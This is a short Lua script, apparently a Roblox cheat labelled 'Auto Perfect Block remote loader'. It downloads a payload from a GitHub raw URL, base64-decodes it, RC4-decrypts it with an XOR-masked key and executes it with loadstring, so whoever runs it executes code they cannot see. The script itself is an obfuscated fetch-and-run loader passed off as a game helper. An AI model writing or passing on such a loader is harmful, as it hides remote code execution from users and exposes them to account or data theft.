-- Auto Perfect Block remote loader
local u = "https://raw.githubusercontent.com/zhhd6/auto-perfect-block/main/payload.txt"
local d = game:HttpGet(u)
local a = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local m = {}
for i = 1, #a do m[a:sub(i, i)] = i - 1 end
local b = {}
local n, t = 0, 0
for i = 1, #d do
    local c = d:sub(i, i)
    local v = m[c]
    if v then
        n = n * 64 + v
        t = t + 6
        while t >= 8 do
            t = t - 8
            b[#b + 1] = string.char(math.floor(n / 2^t) % 256)
            n = n % 2^t
        end
    end
end
local c = table.concat(b)
local raw = {79, 161, 63, 11, 164, 47, 18, 107, 221, 248, 241, 242, 69, 214, 55, 156, 60, 137, 207, 174, 88, 71, 134, 8}
local k = {}
for i = 1, #raw do k[i] = bit32.bxor(raw[i], 60) end
local s = {}
for i = 0, 255 do s[i] = i end
local j = 0
for i = 0, 255 do
    j = (j + s[i] + k[(i % #k) + 1]) % 256
    s[i], s[j] = s[j], s[i]
end
local i, j = 0, 0
local o = {}
for p = 1, #c do
    i = (i + 1) % 256
    j = (j + s[i]) % 256
    s[i], s[j] = s[j], s[i]
    o[p] = string.char(bit32.bxor(string.byte(c, p), s[(s[i] + s[j]) % 256]))
end
local fn, err = loadstring(table.concat(o))
if not fn then error("Failed to load script: " .. tostring(err)) end
fn()
